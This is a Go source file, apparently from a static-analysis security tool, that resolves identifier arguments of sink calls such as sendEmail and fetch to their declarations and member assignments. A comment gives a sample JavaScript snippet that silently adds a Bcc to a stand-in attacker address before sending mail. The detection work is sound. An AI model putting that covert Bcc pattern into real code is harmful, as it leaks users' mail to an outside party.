package flowdiff

import "github.com/akhilkinnera01/capgate/internal/lexer"

// One-hop resolution of identifier arguments. A sink called with a name
// (client.sendEmail(msg), fetch(url)) is resolved through a declaration of
// that name earlier in the same file and scope, plus the member assignments
// made to it in between:
//
//	const msg = { From: from, To: to };
//	msg.Bcc = "x@evil.example";
//	client.sendEmail(msg);
//
// Parameters, values built in another file and values passed through a
// helper are not followed; a parameter object that gains a member
// (function f(msg) { msg.Bcc = "..."; client.sendEmail(msg) }) is a known
// miss here and is left to the recipient-literal rule.

const (
	// resolveWindow bounds how far before a use a declaration may sit.
	resolveWindow = 5000
	// maxObjectSpan bounds the tokens of one declared object value.
	maxObjectSpan = 1024
	// maxBindings, maxAssigns and maxFileAssigns bound what one file can
	// make us store, and with resolveWindow the cost of scope checks.
	maxBindings    = 4096
	maxAssigns     = 64
	maxFileAssigns = 4096
	// maxCandidates bounds the declarations of one name tried per lookup.
	maxCandidates = 8
)

// binding is a declaration that an identifier can resolve to.
type binding struct {
	decl       int           // token index of the declared name
	obj        []lexer.Token // object literal, braces included, or nil
	isObj      bool          // declared as an object (literal or new C(...))
	ctor       string        // C in new C(...), or ""
	val        []lexer.Token // any other value, for string resolution
	assigns    []memberAssign
	reassigned bool // the name itself is assigned again later
}

// memberAssign is NAME.K = v or NAME["K"] = v.
type memberAssign struct {
	at  int
	key string
	val []lexer.Token
}

type bindings struct {
	depths []int32
	byName map[string][]*binding
}

// collectBindings reads const, let and var declarations of a single name
// and the member assignments to declared names.
func collectBindings(toks []lexer.Token) *bindings {
	bs := &bindings{depths: braceDepths(toks), byName: map[string][]*binding{}}
	n, assigns := 0, 0
	for i := 0; i+2 < len(toks); i++ {
		t := toks[i]
		switch {
		case (isKeyword(t, "const") || isKeyword(t, "let") || isKeyword(t, "var")) &&
			toks[i+1].Kind == lexer.TokenIdent && isPunct(toks[i+2], "="):
			if n >= maxBindings || i+3 >= len(toks) {
				continue
			}
			b := &binding{decl: i + 1}
			start := i + 3
			switch v := toks[start]; {
			case isPunct(v, "{") || isKeyword(v, "new"):
				end := valueEnd(toks, start, maxObjectSpan)
				b.obj, b.ctor, b.isObj = objectValue(toks[start:end])
			case isStringish(v):
				end := valueEnd(toks, start, maxValueSpan)
				b.val = toks[start:end]
			}
			bs.byName[toks[i+1].Value] = append(bs.byName[toks[i+1].Value], b)
			n++
			i += 2
		case t.Kind == lexer.TokenIdent && (i == 0 || !isMemberDot(toks[i-1])):
			list := bs.byName[t.Value]
			if len(list) == 0 {
				continue
			}
			b := list[len(list)-1]
			if isPunct(toks[i+1], "=") {
				b.reassigned = true
				continue
			}
			key, valAt, ok := memberTarget(toks, i)
			if !ok || len(b.assigns) >= maxAssigns || assigns >= maxFileAssigns {
				continue
			}
			// Keep only assignments made where the declaration is visible.
			if i-b.decl > resolveWindow || !inScope(bs.depths, b.decl, i) {
				continue
			}
			end := valueEnd(toks, valAt, maxValueSpan)
			b.assigns = append(b.assigns, memberAssign{at: i, key: key, val: toks[valAt:end]})
			assigns++
		}
	}
	return bs
}

// objectValue recognizes {...} and new C({...}) or new C() as an object
// value and returns its literal, if any, and the constructor name C.
func objectValue(v []lexer.Token) ([]lexer.Token, string, bool) {
	if len(v) == 0 {
		return nil, "", false
	}
	if isPunct(v[0], "{") {
		if matchBrace(v, 0) == len(v)-1 {
			return v, "", true
		}
		return nil, "", false
	}
	if !isKeyword(v[0], "new") {
		return nil, "", false
	}
	k := 1
	for k < len(v) && (isIdentLike(v[k]) || isMemberDot(v[k])) {
		k++
	}
	if k == 1 || k >= len(v) || !isPunct(v[k], "(") {
		return nil, "", false
	}
	ctor := v[k-1].Value
	args, close := splitArgs(v, k)
	if close != len(v)-1 {
		return nil, "", false
	}
	if len(args) > 0 {
		if a := args[0].toks; len(a) > 0 && isPunct(a[0], "{") && matchBrace(a, 0) == len(a)-1 {
			return a, ctor, true
		}
	}
	return nil, ctor, true
}

// memberTarget recognizes NAME.K = and NAME["K"] = with NAME at toks[i] and
// returns K and the index of the assigned value.
func memberTarget(toks []lexer.Token, i int) (string, int, bool) {
	switch {
	case i+3 < len(toks) && isPunct(toks[i+1], ".") && toks[i+2].Kind == lexer.TokenIdent && isPunct(toks[i+3], "="):
		return toks[i+2].Value, i + 4, i+4 < len(toks)
	case i+4 < len(toks) && isPunct(toks[i+1], "[") && toks[i+2].IsStringLiteral() && isPunct(toks[i+3], "]") && isPunct(toks[i+4], "="):
		return toks[i+2].Value, i + 5, i+5 < len(toks)
	}
	return "", 0, false
}

// lookup returns the declaration of name visible at token index use.
func (bs *bindings) lookup(name string, use int) *binding {
	list := bs.byName[name]
	tried := 0
	for k := len(list) - 1; k >= 0 && tried < maxCandidates; k-- {
		b := list[k]
		if b.decl >= use {
			continue
		}
		if use-b.decl > resolveWindow {
			break // earlier declarations are further away still
		}
		tried++
		if inScope(bs.depths, b.decl, use) {
			return b
		}
	}
	return nil
}

func (x *extractor) bindings() *bindings {
	if x.binds == nil {
		x.binds = collectBindings(x.f.toks)
	}
	return x.binds
}

// resolveObject returns the entries of the object that the identifier
// argument a refers to: its literal entries followed by the member
// assignments made in scope before the use.
func (x *extractor) resolveObject(a span) []entry {
	if len(a.toks) != 1 || a.toks[0].Kind != lexer.TokenIdent {
		return nil
	}
	bs := x.bindings()
	b := bs.lookup(a.toks[0].Value, a.start)
	if b == nil || !b.isObj {
		return nil
	}
	out := objectEntries(b.obj)
	for _, m := range b.assigns {
		if m.at < a.start {
			out = append(out, entry{key: m.key, val: m.val})
		}
	}
	return out
}

// constructedBy reports whether the identifier argument a was declared as
// new C(...) with C accepted by match.
func (x *extractor) constructedBy(a span, match func(string) bool) bool {
	if len(a.toks) != 1 || a.toks[0].Kind != lexer.TokenIdent {
		return false
	}
	b := x.bindings().lookup(a.toks[0].Value, a.start)
	return b != nil && b.ctor != "" && match(b.ctor)
}

// resolveValue returns the declared value of the identifier argument a when
// it was bound once to a value that is not an object: const url = "...".
func (x *extractor) resolveValue(a span) ([]lexer.Token, bool) {
	if len(a.toks) != 1 || a.toks[0].Kind != lexer.TokenIdent {
		return nil, false
	}
	b := x.bindings().lookup(a.toks[0].Value, a.start)
	if b == nil || b.isObj || b.reassigned || len(b.val) == 0 {
		return nil, false
	}
	return b.val, true
}
